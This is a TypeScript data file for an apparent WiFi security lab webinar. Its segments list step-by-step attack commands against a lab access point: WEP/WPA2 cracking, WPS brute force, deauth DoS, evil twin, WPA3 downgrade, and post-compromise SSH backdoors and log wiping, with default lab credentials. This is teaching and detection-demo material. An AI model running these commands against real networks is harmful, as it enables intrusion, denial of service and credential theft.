/**
 * WiFi Lab run sheet data, shared by /webinar (the run sheet) and /wifi-lab (the overview): the
 * segments with their steps, the hostapd scenarios that can be switched live, and their grouping.
 * Status is a judgement call fixed by the lab setup, not something the API reports.
 */

export type SegmentStatus = "live" | "narrated";

// Approximate MITRE ATT&CK (Enterprise) mapping for discussion purposes —
// there's no official dedicated wifi matrix, so these are the closest
// tactic/technique for framing each segment, not a certified mapping.
export interface AttackTag {
  tactic: string;
  technique: string;
}

export interface Segment {
  id: string;
  title: string;
  status: SegmentStatus;
  statusNote?: string;
  target: "ap-target" | "kali-wifi" | "flipper" | "-";
  steps: string[];
  // Case-insensitive substrings that, when seen in the AP's hostapd
  // journal tail, mean "this segment's traffic just showed up".
  logMarkers: string[];
  attack?: AttackTag;
  // If set, the "Set scenario" buttons can jump ap-target straight into
  // this hostapd security mode for this segment.
  scenario?: WifiScenario;
}

export type WifiScenario =
  | "open"
  | "wep"
  | "hidden-ssid"
  | "mac-filter"
  | "wpa2"
  | "wpa3"
  | "wpa3-transition"
  | "owe"
  | "owe-transition"
  | "wpa2-enterprise"
  | "wpa3-enterprise";

export const SEGMENTS: Segment[] = [
  {
    id: "recon",
    title: "1. Recon / monitor mode",
    status: "live",
    target: "kali-wifi",
    steps: [
      "iw dev",
      "airmon-ng start <iface>",
      "iw dev  # confirm *mon interface",
    ],
    logMarkers: [],
    attack: { tactic: "Reconnaissance", technique: "T1595" },
  },
  {
    id: "basic-bypass",
    title: "1b. Hidden SSID + MAC filtering bypass",
    status: "live",
    statusNote:
      "Two separate AP-side controls, two separate scenarios below — hidden SSID doesn't imply MAC " +
      "filtering is also on, or vice versa. Both found missing a working demo target when checked " +
      "against the HTB curriculum directly: neither control existed in any prior scenario here.",
    target: "ap-target",
    steps: [
      "Set scenario: Hidden SSID (button below)",
      "airodump-ng shows a blank/<length: N> SSID — wait for a client probe or deauth-triggered " +
        "reassociation to reveal the real name in a probe response",
      "Set scenario: MAC Filtering (button below)",
      "Associate with your adapter's real MAC — rejected",
      "macchanger -m AA:BB:CC:DD:EE:FF <iface>  # spoof to the one allowed address, then reassociate",
    ],
    logMarkers: ["denied", "disassoc"],
    attack: { tactic: "Defense Evasion", technique: "T1562" },
  },
  {
    id: "wep",
    title: "2. WEP attacks + crack",
    status: "live",
    statusNote:
      "Covers the full HTB WEP-attacks set against this one scenario: ARP-replay, fragmentation, " +
      "and KoreK chopchop all just need a client associated; café latte targets a client directly " +
      "and works even with ap-target powered off — add the 'wifi-client' role node for a client to " +
      "point it at.",
    target: "ap-target",
    steps: [
      "Set scenario: WEP (button below, or edit hostapd.conf by hand)",
      "On kali-wifi: aireplay-ng --test <iface>  # confirm this adapter can inject at all",
      "Second terminal: airodump-ng -c 6 --bssid <ap-mac> -w cap <iface>",
      "Fake-associate your own MAC FIRST: aireplay-ng -1 0 -a <ap-mac> -h <your-mac> <iface>  # an unassociated MAC's " +
        "frames are ACKed but dropped by the AP ('Is the source MAC associated?') and no new IVs ever appear",
      "ARP replay: aireplay-ng --arpreplay -b <ap-mac> -h <your-mac> <iface>  # needs a real ARP request on the air — " +
        "toggle a client's Wi-Fi off/on so it sends one",
      "Fragmentation: aireplay-ng --fragment -b <ap-mac> <iface>  # builds a keystream, not a full key",
      "ChopChop: aireplay-ng --chopchop -b <ap-mac> <iface>",
      "Café latte (client only, AP can be off): aireplay-ng --caffe-latte -h <client-mac> <iface>",
      "aircrack-ng -w wordlist.txt cap-01.cap",
    ],
    logMarkers: ["wep"],
    attack: { tactic: "Credential Access", technique: "T1110.002" },
    scenario: "wep",
  },
  {
    id: "wpa2",
    title: "3. WPA2 handshake + crack",
    status: "live",
    statusNote:
      "Centerpiece — seed the wordlist with the real passphrase (LabForgeDemo123 by default)",
    target: "ap-target",
    steps: [
      "Set scenario: WPA2 (button below)",
      "airodump-ng --bssid <ap-mac> -c 6 -w cap <iface>",
      "aireplay-ng --deauth 5 -a <ap-mac> <iface>  # force a reassociation",
      "aircrack-ng -w wordlist.txt cap-01.cap",
    ],
    logMarkers: ["wpa", "4-way", "eapol", "handshake"],
    attack: { tactic: "Credential Access", technique: "T1110.002" },
    scenario: "wpa2",
  },
  {
    id: "pmkid",
    title: "4. PMKID capture",
    status: "narrated",
    statusNote:
      "This access point does not give one away: hostapd leaves the PMKID out for a WPA2 passphrase, " +
      "on purpose, so the capture ends without a hash. Many home routers do send it, and then no " +
      "client and no deauth is needed. Contrast with segment 3.",
    target: "ap-target",
    steps: [
      "hcxdumptool -i <iface> -w pmkid.pcapng  # against a router that sends a PMKID",
      "hcxpcapngtool -o hashes.22000 pmkid.pcapng",
      "hashcat -m 22000 hashes.22000 wordlist.txt",
    ],
    logMarkers: ["eapol"],
    attack: { tactic: "Credential Access", technique: "T1110.002" },
  },
  {
    id: "wps",
    title: "5. WPS process",
    status: "live",
    statusNote:
      "WPS rides on the WPA2 scenario (hostapd needs the full device-identity block, not just " +
      "wps_state, or wash sees nothing at all here — found missing entirely on a direct check " +
      "against the HTB curriculum, now fixed). wash/reaver's online-PIN and push-button flows are " +
      "genuinely live against this AP. Pixie-Dust specifically still won't fire — stock hostapd has " +
      "no vulnerable nonce bug — so that one step stays narrated: show the process, say why it stalls.",
    target: "ap-target",
    steps: [
      "Set scenario: WPA2 (button below) — WPS is enabled whenever WPA2 is active",
      "wash -i <iface>",
      "reaver -i <iface> -b <ap-mac> -vv",
      "Push-button config: hold the AP's (simulated) WPS button, reaver -i <iface> -b <ap-mac> -push-button-exchange -vv",
      "AP DoS during a PIN run: mdk4 <mon-iface> d -c 6  # crashes/locks the target, a real finding even when Pixie-Dust can't fire",
    ],
    logMarkers: ["wps"],
    attack: { tactic: "Credential Access", technique: "T1110.001" },
    scenario: "wpa2",
  },
  {
    id: "eviltwin",
    title: "6. Evil twin / captive portal",
    status: "live",
    statusNote:
      "Needs the 'captive-portal' role added to ap-target (alongside 'hostapd') — then run " +
      "fluxion/airgeddon/wifiphisher from kali-wifi against it, or hit it directly at " +
      "http://10.50.50.1/ once a client associates. A handheld Flipper Zero + Marauder run is " +
      "still the no-lab-changes fallback for an audience without a VM target.",
    target: "ap-target",
    steps: [
      "On kali-wifi: aireplay-ng --deauth 0 -a <ap-mac> <iface>  # push clients off the real AP",
      "wifiphisher -i <iface> -e LabForge-Demo-AP, or hand-roll with hostapd+dnsmasq on kali-wifi",
      "Walled-garden demo without a rogue AP: associate normally, then curl http://10.50.50.1/ — " +
        "try /login (SQLi), /?name=<script> (XSS), /upload (path traversal), " +
        "/admin -H 'Host: portal.internal' (host-header bypass), " +
        "/authorize?mac=<victim-mac> then /status?mac=<victim-mac> (MAC-spoofing bypass)",
    ],
    logMarkers: ["deauth"],
    attack: { tactic: "Credential Access", technique: "T1557" },
  },
  {
    id: "deauth",
    title: "7. Deauth-based DoS",
    status: "live",
    statusNote: "A real technique, not RF jamming",
    target: "ap-target",
    steps: [
      "aireplay-ng --deauth 0 -a <ap-mac> <iface>  # continuous",
      "mdk4 <mon-iface> d -b blacklist.txt  # alternate tool, scriptable against a MAC allowlist/denylist",
    ],
    logMarkers: ["deauth", "disassoc"],
    attack: { tactic: "Impact", technique: "T1498" },
  },
  {
    id: "wpa3",
    title: "8. WPA3 / SAE (pure)",
    status: "narrated",
    statusNote:
      "SAE resists offline dictionary attacks by design. On the cheap Realtek adapter specifically, hostapd refuses to even start in WPA3 mode — that driver doesn't advertise 802.11w (management frame protection), which SAE requires. Worth narrating as its own finding, not just the crypto argument.",
    target: "ap-target",
    steps: [
      "Set scenario: WPA3 (button below)",
      "Show a capture attempt failing, then explain why",
    ],
    logMarkers: ["sae"],
    attack: {
      tactic: "Credential Access",
      technique: "T1110.002 (resisted by design)",
    },
    scenario: "wpa3",
  },
  {
    id: "wpa3-downgrade",
    title: "9. WPA3 transition-mode downgrade + Evil Twin",
    status: "live",
    statusNote:
      "Transition mode accepts both a WPA2-PSK and an SAE client on the same SSID, so a client " +
      "that would otherwise negotiate SAE can be talked down to the weaker PSK side — then cracked " +
      "like segment 3.",
    target: "ap-target",
    steps: [
      "Set scenario: WPA3 Transition (button below)",
      "On kali-wifi: aireplay-ng --deauth 5 -a <ap-mac> <iface>  # force a reassociation",
      "Clone the SSID as WPA2-only on a second adapter (airbase-ng/hostapd) to pull a transition-" +
        "aware client onto the rogue AP instead of SAE",
      "aircrack-ng -w wordlist.txt cap-01.cap  # same crack as segment 3, against the PSK side",
    ],
    logMarkers: ["sae", "wpa"],
    attack: { tactic: "Credential Access", technique: "T1557" },
    scenario: "wpa3-transition",
  },
  {
    id: "owe",
    title: "10. Enhanced Open (OWE)",
    status: "narrated",
    statusNote:
      "OWE has no PSK to crack — the live angle is that it authenticates the LINK, not the AP, so " +
      "a cloned SSID (open or OWE) is indistinguishable to a client.",
    target: "ap-target",
    steps: [
      "Set scenario: OWE (button below)",
      "airodump-ng shows an unauthenticated, encrypted AP — no handshake to capture",
    ],
    logMarkers: ["owe"],
    attack: {
      tactic: "Credential Access",
      technique: "T1557 (link-only auth, not AP auth)",
    },
    scenario: "owe",
  },
  {
    id: "owe-transition",
    title: "10b. OWE Transition Mode Evil Twin",
    status: "live",
    statusNote:
      "Real OWE transition needs TWO BSSIDs (one Open, one OWE, each pointing at the other) — " +
      "unlike SAE's single-BSS transition mode in segment 9. The hostapd role tries to bring up a " +
      "second AP-mode VIF for this at provision time; whether the adapter/driver actually supports " +
      "two concurrent AP interfaces is hardware-dependent. If it doesn't, switching to this scenario " +
      "fails with a clear message instead of silently doing nothing — check that message before " +
      "assuming the lab is broken.",
    target: "ap-target",
    steps: [
      "Set scenario: OWE Transition (button below)",
      "airodump-ng shows two BSSIDs advertising the same pair of SSIDs — point out the " +
        "owe_transition_bssid/ssid elements tying them together",
      "Clone just the Open BSSID on kali-wifi (airbase-ng -e LabForge-Open) to strip a client down " +
        "to the unauthenticated side",
    ],
    logMarkers: ["owe"],
    attack: { tactic: "Credential Access", technique: "T1557" },
    scenario: "owe-transition",
  },
  {
    id: "enterprise",
    title: "11. WPA2/WPA3-Enterprise (802.1x / RADIUS)",
    status: "live",
    statusNote:
      "Needs a node with the 'freeradius' role in this lab's topology — the scenario buttons below " +
      "auto-discover its IP, no manual wiring. Test identity: labforge / LabForgeDemo123 (PEAP/" +
      "MSCHAPv2). Enterprise Evil-Twin / PEAP-relay against a real client still needs eaphammer " +
      "run from kali-wifi, same as the basic Evil Twin segment.",
    target: "ap-target",
    steps: [
      "Set scenario: WPA2-Enterprise or WPA3-Enterprise (buttons below)",
      "wpa_supplicant -i <iface> -Dnl80211 -c <eap.conf with labforge/LabForgeDemo123>",
      "eaphammer -i <iface> --cert-wizard  # Enterprise Evil Twin / PEAP relay, run manually",
      "Watch Access-Accept/Reject land live in the 'radius · freeradius log' panel on this dashboard",
    ],
    logMarkers: ["eap", "wpa"],
    attack: { tactic: "Credential Access", technique: "T1110" },
    scenario: "wpa2-enterprise",
  },
  {
    id: "post-compromise",
    title: "12. Post-compromise: SSH persistence & log tampering",
    status: "live",
    statusNote:
      "Be precise with the audience here: real Salt Typhoon reporting (CISA/Talos, 2024-2025) " +
      "describes router management-plane/firmware/SSH compromise, not 802.11-layer attacks — there's " +
      "no public reporting of deauth/rogue-AP/WPS abuse in that campaign. Don't claim segments 1-11 " +
      "ARE Salt Typhoon. The honest framing: any of those WiFi-layer attacks is a plausible way a " +
      "real attacker gets an initial foothold on a SOHO device, and what happens next — new SSH " +
      "keys, new local accounts, clearing logs to cover tracks — is the actual, well-documented " +
      "post-compromise playbook from that reporting, fully reproducible here because ap-target is a " +
      "real Debian box reachable over SSH once any prior segment gets you onto its network.",
    target: "ap-target",
    steps: [
      "From kali-wifi, SSH to ap-target with whatever credentials the prior segment yielded " +
        "(vagrant/ChangeMe123 by default)",
      "Persistence — add a key: echo '<attacker-pubkey>' >> ~/.ssh/authorized_keys",
      "Persistence — new account: sudo useradd -m backdoor && sudo passwd backdoor",
      "Defense evasion — try to cover tracks: sudo journalctl --vacuum-time=1s ; sudo truncate -s0 " +
        "/var/log/auth.log",
      "Watch the Wazuh dashboard on siem: each step above should land as its own alert within " +
        "seconds (FIM on authorized_keys/passwd, new-account creation, the log-tampering attempt " +
        "itself) — the point being that covering your tracks is the signal that gets you caught.",
    ],
    logMarkers: ["authorized_keys", "useradd", "backdoor"],
    attack: { tactic: "Persistence", technique: "T1098 / T1136 / T1070" },
  },
];

// Groups the run-sheet into named phases so a 13-segment list reads as a
// story (recon → legacy → personal crypto → social engineering → DoS →
// enterprise) instead of a flat scroll. Referencing SEGMENTS.id keeps this
// a presentation-only grouping — it doesn't change segment numbering, and
// a segment left out of every list here still renders, just ungrouped, so
// adding a new segment can never silently vanish from the page.
export const SEGMENT_PHASES: Array<{ label: string; ids: string[] }> = [
  { label: "Recon & basic bypass", ids: ["recon", "basic-bypass"] },
  { label: "WEP", ids: ["wep"] },
  {
    label: "WPA2 / WPA3 Personal",
    ids: [
      "wpa2",
      "pmkid",
      "wps",
      "wpa3",
      "wpa3-downgrade",
      "owe",
      "owe-transition",
    ],
  },
  { label: "Social engineering", ids: ["eviltwin"] },
  { label: "Denial of service", ids: ["deauth"] },
  { label: "Enterprise (802.1x)", ids: ["enterprise"] },
  {
    label: "Post-compromise (SOHO-router-compromise analogy)",
    ids: ["post-compromise"],
  },
];

export function segmentPhase(id: string): string | null {
  return SEGMENT_PHASES.find((p) => p.ids.includes(id))?.label ?? null;
}

// Grouped so the button row wraps by meaning instead of by whatever fits on
// a line — matters on a projector at a narrower resolution, where 9 flat
// buttons wrap mid-group and the presenter loses track of which row is which.
export const SCENARIO_GROUPS: Array<{
  label: string;
  scenarios: Array<{ id: WifiScenario; label: string }>;
}> = [
  {
    label: "Open / legacy",
    scenarios: [
      { id: "open", label: "Open" },
      { id: "wep", label: "WEP" },
    ],
  },
  {
    label: "Basic control bypass",
    scenarios: [
      { id: "hidden-ssid", label: "Hidden SSID" },
      { id: "mac-filter", label: "MAC Filtering" },
    ],
  },
  {
    label: "Personal (PSK/SAE)",
    scenarios: [
      { id: "wpa2", label: "WPA2" },
      { id: "wpa3", label: "WPA3" },
      { id: "wpa3-transition", label: "WPA3 Transition" },
      { id: "owe", label: "OWE" },
      { id: "owe-transition", label: "OWE Transition" },
    ],
  },
  {
    label: "Enterprise (802.1x)",
    scenarios: [
      { id: "wpa2-enterprise", label: "WPA2-Enterprise" },
      { id: "wpa3-enterprise", label: "WPA3-Enterprise" },
    ],
  },
];
export const SCENARIOS: Array<{ id: WifiScenario; label: string }> =
  SCENARIO_GROUPS.flatMap((g) => g.scenarios);
